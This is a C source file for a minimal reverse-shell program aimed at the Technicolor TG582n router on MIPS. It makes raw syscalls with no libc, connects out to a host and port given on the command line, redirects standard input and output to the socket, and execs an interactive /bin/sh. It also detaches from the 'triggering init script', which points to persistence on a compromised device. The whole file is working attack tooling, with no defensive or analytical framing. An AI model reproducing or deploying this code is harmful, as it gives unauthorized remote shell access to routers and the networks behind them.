/*
 * Tiny reverse-shell netcat for the Techicolor TG582n (Linux 2.6.30, MIPS o32).
 *
 * Usage:
 *   nc [-e /bin/sh] HOST PORT
 *
 * Connects to HOST:PORT, attaches the TCP socket to stdin/stdout/stderr and
 * execs the shell.  It uses the kernel syscall ABI directly (no libc), so it
 * runs on the target CPU without triggering MIPS32r2-only instructions and
 * does not depend on glibc/uClibc.
 *
 * Build with ./build_nc.sh (mips-linux-gnu-gcc -march=mips32 -nostdlib).
 */
typedef unsigned int u32;
typedef unsigned short u16;
typedef unsigned char u8;

static long last_errno;

static long sys4(long n, long a, long b, long c, long d)
{
	register long v0 __asm__("$2") = n;
	register long a0 __asm__("$4") = a;
	register long a1 __asm__("$5") = b;
	register long a2 __asm__("$6") = c;
	register long a3 __asm__("$7") = d;

	__asm__ volatile("syscall"
		: "+r"(v0), "+r"(a0), "+r"(a1), "+r"(a2), "+r"(a3)
		:
		: "$1", "$3", "$8", "$9", "$10", "$11", "$12", "$13",
		  "$14", "$15", "$24", "$25", "memory");
	if (a3) {
		last_errno = (v0 < 0) ? -v0 : v0;
		return -1;
	}
	return v0;
}

struct sockaddr_in {
	u16 sin_family;
	u16 sin_port;
	u32 sin_addr;
	u8  zero[8];
};

static const char shell_default[] = "/bin/sh";
static const char env_path[] = "PATH=/bin:/usr/bin:/sbin:/usr/sbin";
static const char env_home[] = "HOME=/";
static const char env_term[] = "TERM=vt102";
static char *const shell_envp[] = {
	(char *)env_path, (char *)env_home, (char *)env_term, 0
};

static long slen(const char *s)
{
	long n = 0;
	while (s[n])
		n++;
	return n;
}

static int streq(const char *a, const char *b)
{
	while (*a && *a == *b) {
		a++;
		b++;
	}
	return *a == *b;
}

static void wr(int fd, const char *s)
{
	long n = slen(s);
	while (n > 0) {
		long r = sys4(4004, fd, (long)s, n, 0);
		if (r <= 0)
			break;
		s += r;
		n -= r;
	}
}

static void wdec(int fd, long v)
{
	char buf[24];
	int i = 0;
	char tmp[24];
	int j = 0;

	if (v < 0) {
		wr(fd, "-");
		v = -v;
	}
	if (v == 0)
		tmp[j++] = '0';
	while (v > 0) {
		tmp[j++] = (char)('0' + (v % 10));
		v /= 10;
	}
	while (j > 0)
		buf[i++] = tmp[--j];
	buf[i] = 0;
	wr(fd, buf);
}

static void fail(const char *msg)
{
	wr(2, "nc: ");
	wr(2, msg);
	if (last_errno) {
		wr(2, " errno=");
		wdec(2, last_errno);
	}
	wr(2, "\n");
}

static int parse_ip4(const char *s, u32 *out)
{
	u32 v = 0;
	int octets = 0;
	int part = 0;
	int digits = 0;

	while (*s) {
		char c = *s++;
		if (c >= '0' && c <= '9') {
			part = part * 10 + (c - '0');
			if (++digits > 3 || part > 255)
				return -1;
		} else if (c == '.') {
			if (!digits)
				return -1;
			v = (v << 8) | (u32)part;
			octets++;
			part = digits = 0;
		} else {
			return -1;
		}
	}
	if (!digits || octets != 3)
		return -1;
	v = (v << 8) | (u32)part;
	*out = v;
	return 0;
}

static int parse_port(const char *s, u16 *out)
{
	long v = 0;
	int digits = 0;

	while (*s) {
		char c = *s++;
		if (c < '0' || c > '9' || ++digits > 5)
			return -1;
		v = v * 10 + (c - '0');
		if (v > 65535)
			return -1;
	}
	if (!digits || v == 0)
		return -1;
	*out = (u16)v; /* target is big-endian: host value is network order */
	return 0;
}

void cstart(unsigned long *sp)
{
	long argc = (long)sp[0];
	char **argv = (char **)&sp[1];
	long i;
	const char *shell = shell_default;
	u32 ip = 0;
	u16 port = 0;
	long fd = -1;
	long rc;
	struct sockaddr_in sa;
	char *const sh_argv[] = { (char *)"sh", (char *)"-i", 0 };
	unsigned long ts[2];

	/* Detach from the triggering init script/terminal where possible. */
	sys4(4066, 0, 0, 0, 0);

	i = 1;
	while (i < argc && streq(argv[i], "-e")) {
		if (i + 1 >= argc) {
			wr(2, "usage: nc [-e /bin/sh] HOST PORT\n");
			sys4(4001, 2, 0, 0, 0);
		}
		shell = argv[i + 1];
		i += 2;
	}
	if (i + 2 > argc) {
		wr(2, "usage: nc [-e /bin/sh] HOST PORT\n");
		sys4(4001, 2, 0, 0, 0);
	}
	if (parse_ip4(argv[i], &ip) < 0 || parse_port(argv[i + 1], &port) < 0) {
		wr(2, "nc: invalid host or port\n");
		sys4(4001, 2, 0, 0, 0);
	}

	sa.sin_family = 2;
	sa.sin_port = port;
	sa.sin_addr = ip;
	for (i = 0; i < 8; i++)
		sa.zero[i] = 0;

	/* Retry briefly in case the network stack is still settling. */
	for (i = 0; i < 10; i++) {
		fd = sys4(4183, 2, 2, 0, 0); /* socket(AF_INET, SOCK_STREAM, 0) */
		if (fd >= 0) {
			last_errno = 0;
			rc = sys4(4170, fd, (long)&sa, sizeof(sa), 0); /* connect */
			if (rc == 0)
				break;
			sys4(4006, fd, 0, 0, 0);
			fd = -1;
		}
		if (i != 9) {
			ts[0] = 1;
			ts[1] = 0;
			sys4(4166, (long)ts, 0, 0, 0); /* nanosleep 1s */
		}
	}
	if (fd < 0) {
		fail("connect failed");
		sys4(4001, 1, 0, 0, 0);
	}

	last_errno = 0;
	sys4(4063, fd, 0, 0, 0); /* dup2(fd, 0) */
	sys4(4063, fd, 1, 0, 0); /* dup2(fd, 1) */
	sys4(4063, fd, 2, 0, 0); /* dup2(fd, 2) */
	if (fd > 2)
		sys4(4006, fd, 0, 0, 0);

	wr(1, "TG582N_NC_SHELL_READY\n");
	last_errno = 0;
	sys4(4011, (long)shell, (long)sh_argv, (long)shell_envp, 0);
	fail("exec failed");
	sys4(4001, 127, 0, 0, 0);
	for (;;) {}
}
